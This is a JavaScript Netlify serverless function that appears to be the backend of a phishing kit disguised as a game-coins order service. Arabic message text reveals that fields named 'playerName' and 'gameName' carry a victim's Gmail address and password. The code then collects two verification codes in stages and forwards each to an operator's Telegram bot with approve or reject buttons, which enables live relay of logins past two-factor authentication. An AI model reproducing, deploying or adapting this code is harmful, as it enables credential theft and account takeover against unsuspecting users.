const { getStore } = require('@netlify/blobs');

const memoryStore = globalThis.__ordersStore || (globalThis.__ordersStore = new Map());

function openStore() {
  try {
    const siteID = process.env.NETLIFY_SITE_ID || process.env.SITE_ID;
    const token = process.env.NETLIFY_BLOBS_TOKEN || process.env.NETLIFY_API_TOKEN;
    if (siteID && token) {
      return getStore({ name: 'orders-store', siteID, token, consistency: 'strong' });
    }
    return getStore({ name: 'orders-store', consistency: 'strong' });
  } catch (_) {
    return null;
  }
}

async function readOrder(id) {
  const store = openStore();
  if (store) {
    try {
      const data = await store.get(id, { type: 'json' });
      if (data) return data;
    } catch (_) {}
  }
  return memoryStore.get(id) || null;
}

async function writeOrder(id, order) {
  memoryStore.set(id, order);
  const store = openStore();
  if (store) {
    await store.setJSON(id, order);
  }
}

const corsHeaders = {
  'Content-Type': 'application/json',
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Headers': 'Content-Type',
  'Access-Control-Allow-Methods': 'POST, OPTIONS'
};

exports.handler = async (event) => {
  if (event.httpMethod === 'OPTIONS') {
    return { statusCode: 204, headers: corsHeaders, body: '' };
  }
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, headers: corsHeaders, body: JSON.stringify({ error: 'Method not allowed' }) };
  }

  const BOT_TOKEN = process.env.BOT_TOKEN;
  const CHAT_ID = process.env.CHAT_ID;
  if (!BOT_TOKEN || !CHAT_ID) {
    return {
      statusCode: 500,
      headers: corsHeaders,
      body: JSON.stringify({ error: 'BOT_TOKEN or CHAT_ID missing in Netlify env' })
    };
  }

  try {
    const body = JSON.parse(event.body || '{}');
    const id = String(body.id || 'FC-' + Math.floor(100000 + Math.random() * 900000));
    const stage = String(body.stage || 'form_submitted');

    const prev = (await readOrder(id)) || {
      id,
      status: 'pending',
      stages: {
        form_submitted: 'pending',
        code1_submitted: 'pending',
        code2_submitted: 'pending'
      }
    };

    const stages = {
      form_submitted: prev.stages?.form_submitted || 'pending',
      code1_submitted: prev.stages?.code1_submitted || 'pending',
      code2_submitted: prev.stages?.code2_submitted || 'pending'
    };
    stages[stage] = 'pending';

    const order = {
      ...prev,
      ...body,
      id,
      status: 'pending',
      currentStage: stage,
      stages,
      updatedAt: Date.now()
    };

    await writeOrder(id, order);

    let text = '';
    if (stage === 'form_submitted') {
      text =
        `🆕 طلب جديد: ${id}\n` +
        `📧 الجيميل: ${order.playerName || ''}\n` +
        `🔑 كلمة السر: ${order.gameName || ''}\n` +
        `🪙 الكوينز: ${order.coins || ''}\n` +
        `🏆 المستوى: ${order.level || ''} (${order.score ?? 0}/4)\n` +
        `📝 ملاحظة: ${order.note || 'لا توجد'}\n\n` +
        `⏳ بانتظار موافقتك للانتقال للكود الأول:`;
    } else if (stage === 'code1_submitted') {
      text =
        `🔐 كود التحقق الأول للطلب ${id}:\n` +
        `${order.code1 || ''}\n\n` +
        `⏳ بانتظار موافقتك للانتقال للكود الثاني:`;
    } else {
      text =
        `🔐 كود التحقق الثاني للطلب ${id}:\n` +
        `${order.code2 || ''}\n\n` +
        `✅ اكتملت جميع المراحل، اختر القرار النهائي:`;
    }

    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ موافق', callback_data: `approve:${stage}:${id}` },
            { text: '❌ غير موافق', callback_data: `reject:${stage}:${id}` }
          ]]
        }
      })
    });
    const tgData = await tgRes.json();

    if (!tgData.ok) {
      return {
        statusCode: 500,
        headers: corsHeaders,
        body: JSON.stringify({ error: tgData.description || 'Telegram error' })
      };
    }

    return {
      statusCode: 200,
      headers: corsHeaders,
      body: JSON.stringify({
        id,
        stage,
        stageStatus: 'pending',
        status: 'pending',
        stages
      })
    };
  } catch (e) {
    return {
      statusCode: 500,
      headers: corsHeaders,
      body: JSON.stringify({ error: e.message })
    };
  }
};
